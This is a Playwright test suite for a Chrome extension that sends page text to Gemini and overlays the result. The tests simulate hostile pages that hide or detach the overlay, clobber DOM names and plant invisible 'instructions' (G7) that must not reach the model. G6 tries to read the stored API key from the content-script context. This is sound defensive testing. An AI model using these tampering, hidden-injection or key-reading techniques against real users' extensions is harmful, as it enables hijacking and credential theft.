    const GREEN = [0, 160, 0];
    const RED = [255, 0, 0];
    const COVER = "position:fixed;inset:0;width:100vw;height:100vh;max-width:none;max-height:none;margin:0;padding:0;border:0;background:rgb(255,0,0)";
    // Gemini への要求の本文を記録する（抽出された本文を確かめる）
    const mockRecording = (html) =>
      sw.evaluate((body) => {
        self.__geminiRequests = [];
        self.fetch = async (_url, init) => {
          self.__geminiRequests.push(String(init?.body ?? ""));
          return new Response(body);
        };
      }, JSON.stringify({ candidates: [{ content: { parts: [{ text: html }] }, finishReason: "STOP" }] }));
    await mockRecording(`<!doctype html><html><head><title>t</title><style>html,body{margin:0;background:rgb(0,160,0)}</style></head><body><main><section><h1>結果</h1></section></main></body></html>`);
    const settleOn = async (page, expected, timeout = 4000) => {
      const deadline = Date.now() + timeout;
      let last = await pixel(page, 640, 600);
      while (!near(last, expected) && Date.now() < deadline) {
        await sleep(150);
        last = await pixel(page, 640, 600);
      }
      return last;
    };
    const shownAt = async (path = "/") => {
      const page = await context.newPage();
      await page.goto(url(path));
      await page.bringToFront();
      const tabId = await tabIdOf(sw, `${origin}/*`);
      const started = await send({ type: "START", tabId });
      await sleep(2800);
      return { page, tabId, started };
    };
    const stateOf = async (tabId) => send({ type: "GET_STATE", tabId });
    const waitIdle = async (tabId, timeout = 3000) => {
      const deadline = Date.now() + timeout;
      let state = await stateOf(tabId);
      while (state.status !== "idle" && Date.now() < deadline) {
        await sleep(100);
        state = await stateOf(tabId);
      }
      return state;
    };
    const showCover = (page) => page.evaluate((style) => {
      const el = document.createElement("div");
      el.setAttribute("popover", "manual");
      el.style.cssText = style;
      document.body.append(el);
      el.showPopover();
    }, COVER);

    // G1: ページが、ホストを hidePopover() で閉じてから、自分の popover を重ねる（以前は、こちらの hidePopover() が
    //     毎回 InvalidStateError を投げ、showPopover() に届かず、二度と載せ直せなかった）
    {
      const { page } = await shownAt();
      await page.evaluate(() => document.getElementById("pageviz-root").hidePopover());
      await showCover(page);
      const covered = await settleOn(page, GREEN);
      check("G: ページがホストを hidePopover() で閉じてから popover を重ねても、結果が上に戻る", near(covered, GREEN), `画素=${JSON.stringify(covered)}（赤ならページの画面が上）`);
      // 繰り返しても（以前は、一度閉じられると、以後ずっと載せ直せなかった）
      await page.evaluate(() => { document.getElementById("pageviz-root").hidePopover(); document.querySelector("[popover]:not(#pageviz-root)").hidePopover(); });
      await showCover(page);
      const again = await settleOn(page, GREEN);
      check("G: 2 回目の hidePopover() の後も、結果が上に戻る", near(again, GREEN), `画素=${JSON.stringify(again)}`);
      await page.close();
    }

    // G2: ホストの属性の改変（popover の除去・display:none・inert・hidden・class）は、元に戻る
    const TAMPERS = {
      "popover 属性を外して popover を重ねる": (host) => host.removeAttribute("popover"),
      "style で display:none !important にする": (host) => host.style.setProperty("display", "none", "important"),
      "hidden にする": (host) => { host.hidden = true; },
      "inert にする": (host) => { host.inert = true; },
      "class を付ける（ページの CSS で隠す）": (host) => { host.className = "x"; },
    };
    for (const [name, tamper] of Object.entries(TAMPERS)) {
      const { page } = await shownAt();
      await page.evaluate(`(${tamper.toString()})(document.getElementById("pageviz-root"))`);
      await showCover(page);
      const covered = await settleOn(page, GREEN);
      const attrs = await page.evaluate(() => {
        const host = document.getElementById("pageviz-root");
        return host ? { names: host.getAttributeNames().sort(), open: host.matches(":popover-open"), inert: host.inert } : null;
      });
      check(`G: ページがホストに「${name}」をしても、属性が戻り、結果が上に出る`, near(covered, GREEN) && attrs?.names.join(",") === "id,popover,style" && attrs.open && !attrs.inert, JSON.stringify({ covered, attrs }));
      await page.close();
    }

    // G3: inert にされた後も、閉じるボタンを押せる（押すと、元のページに戻り、状態が「待機」になる）
    {
      const { page, tabId } = await shownAt();
      await page.evaluate(() => { document.getElementById("pageviz-root").inert = true; });
      await sleep(200);
      await page.mouse.click(1280 - 14 - 40, 14 + 12); // 右上の「元の表示に戻す」
      const gone = await page.waitForFunction(() => !document.getElementById("pageviz-root"), null, { timeout: 4000 }).then(() => true, () => false);
      const state = await waitIdle(tabId);
      check("G: inert にされた後も、閉じるボタンで解除でき、状態が「待機」になる", gone && state.status === "idle", JSON.stringify({ gone, state }));
      await page.close();
    }

    // G4: ホストを取り外す・同じ場所に付け直す（iframe が読み込み直しになり、結果が消える）・inert な要素の中へ移す。
    //     どれも、表示を終わりにして、状態を「待機」にする（以前は、ポップアップが「図解を表示しています。」のままだった）。
    const DETACHES = {
      "取り外す（host.remove()）": () => document.getElementById("pageviz-root").remove(),
      "同じ場所に付け直す": () => document.documentElement.append(document.getElementById("pageviz-root")),
      "inert な要素の中へ移す": () => { const box = document.createElement("div"); box.inert = true; document.body.append(box); box.append(document.getElementById("pageviz-root")); },
    };
    for (const [name, detach] of Object.entries(DETACHES)) {
      const { page, tabId } = await shownAt();
      const before = await stateOf(tabId);
      await page.evaluate(`(${detach.toString()})()`);
      const state = await waitIdle(tabId);
      const host = await page.evaluate(() => !!document.getElementById("pageviz-root"));
      check(`G: ページがホストを「${name}」と、表示を終わりにして、状態が「待機」になる`, before.status === "done" && state.status === "idle" && !host, JSON.stringify({ before, state, host }));
      await page.close();
    }

    // G5: 名前つきの要素で、コンテンツスクリプトの組み込みを覆い隠すページでも、抽出・表示・解除が動く
    {
      const { page, tabId, started } = await shownAt("/clobber");
      const sent = await sw.evaluate(() => self.__geminiRequests.at(-1) ?? "");
      check("G: 覆い隠しのあるページでも、START は done になる（重複注入の印・抽出・表示が止まらない）", started.status === "done", JSON.stringify(started));
      check("G: 本文が抽出され、本文の中のフォーム（remove が覆い隠されている）は除かれる", sent.includes("覆い隠しの検証用の本文です。") && !sent.includes("削除") && sent.includes("本当のタイトル"), sent.slice(0, 200));
      const placement = await page.evaluate(() => {
        const host = document.getElementById("pageviz-root");
        const html = Object.getOwnPropertyDescriptor(Document.prototype, "documentElement").get.call(document);
        return { exists: !!host, parentIsHtml: host?.parentElement === html, inert: host ? host.closest("[inert]") !== null : null };
      });
      check("G: ホストは、本物の <html> の直下に付く（inert の中の <form name=documentElement> ではない）", placement.exists && placement.parentIsHtml && placement.inert === false, JSON.stringify(placement));
      const shown = await settleOn(page, GREEN);
      check("G: 結果が表示される", near(shown, GREEN), JSON.stringify(shown));
      await page.mouse.click(1280 - 14 - 40, 14 + 12);
      const gone = await page.waitForFunction(() => !document.getElementById("pageviz-root"), null, { timeout: 4000 }).then(() => true, () => false);
      const state = await waitIdle(tabId);
      check("G: 閉じるボタンで解除でき、状態が「待機」になる", gone && state.status === "idle", JSON.stringify({ gone, state }));
      await page.close();
    }

    // G7: CSS で見えない本文を、抽出しない（実 Chromium の計算済みのスタイル）。見えるグラデーションの文字は、残す。
    {
      const { page, tabId, started } = await shownAt("/hidden");
      const sent = await sw.evaluate(() => self.__geminiRequests.at(-1) ?? "");
      const leaked = ["不可視の祖先の命令", "折りたたみの命令", "極薄の命令", "極小の命令", "透明色の命令", "隠し画像の命令"].filter((t) => sent.includes(t));
      const kept = ["見える本文です。", "グラデーションの見出し", "[画像: 見える画像]"].filter((t) => sent.includes(t));
      check("G: 不可視の祖先の中の main・見えない画像・極薄・極小・透明な文字を、本文に入れない", started.status === "done" && leaked.length === 0, JSON.stringify({ started, leaked }));
      check("G: 見える本文・グラデーションの文字（background-clip: text）・見える画像の代替テキストは、残す", kept.length === 3, JSON.stringify({ kept }));
      await restore(page, tabId);
      await page.close();
    }

    // G6: コンテンツスクリプトの文脈（Isolated World）から、storage.local の API キーを読めない（侵害されたレンダラの代わり）。
    //     拡張機能のページ（設定画面）からは、読める（対照）。
    {
      const { page } = await shownAt();
      const session = await context.newCDPSession(page);
      const contexts = [];
      session.on("Runtime.executionContextCreated", (event) => contexts.push(event.context));
      await session.send("Runtime.enable");
      await sleep(300);
      const isolated = contexts.find((c) => c.auxData?.type === "isolated" && String(c.origin).startsWith(`chrome-extension://${id}`));
      let result = { error: "コンテンツスクリプトの文脈が見つからない", contexts: contexts.map((c) => [c.name, c.origin, c.auxData?.type]) };
      if (isolated) {
        const evaluated = await session.send("Runtime.evaluate", {
          contextId: isolated.id,
          awaitPromise: true,
          returnByValue: true,
          expression: `(async () => {
            const out = {};
            for (const area of ["local", "session"]) {
              try { const got = await chrome.storage[area].get(null); out[area] = { read: true, keys: Object.keys(got) }; }
              catch (e) { out[area] = { read: false, error: String(e && e.message || e) }; }
            }
            try { await chrome.storage.local.set({ consent: { version: 999, acceptedAt: 1 } }); out.write = true; } catch (e) { out.write = false; }
            return out;
          })()`,
        });
        result = evaluated.result?.value ?? evaluated;
      }
      await session.detach().catch(() => {});
      check("G: コンテンツスクリプトの文脈から、storage.local（API キー・同意）を読めない", result.local?.read === false, JSON.stringify(result));
      check("G: コンテンツスクリプトの文脈から、storage.local に書けない（同意を偽装できない）", result.write === false, JSON.stringify(result));
      check("G: コンテンツスクリプトの文脈から、storage.session（処理状態）を読めない", result.session?.read === false, JSON.stringify(result));
      const options = await context.newPage();
      await options.goto(`chrome-extension://${id}/options.html`);
      const fromOptions = await options.evaluate(() => chrome.storage.local.get("apiKey").then((r) => typeof r.apiKey === "string" && r.apiKey.length > 0, () => false));
      check("G: 拡張機能のページ（設定画面）からは、storage.local の API キーを読める（対照）", fromOptions === true);
      await options.close();
      await page.close();
    }
  }
});
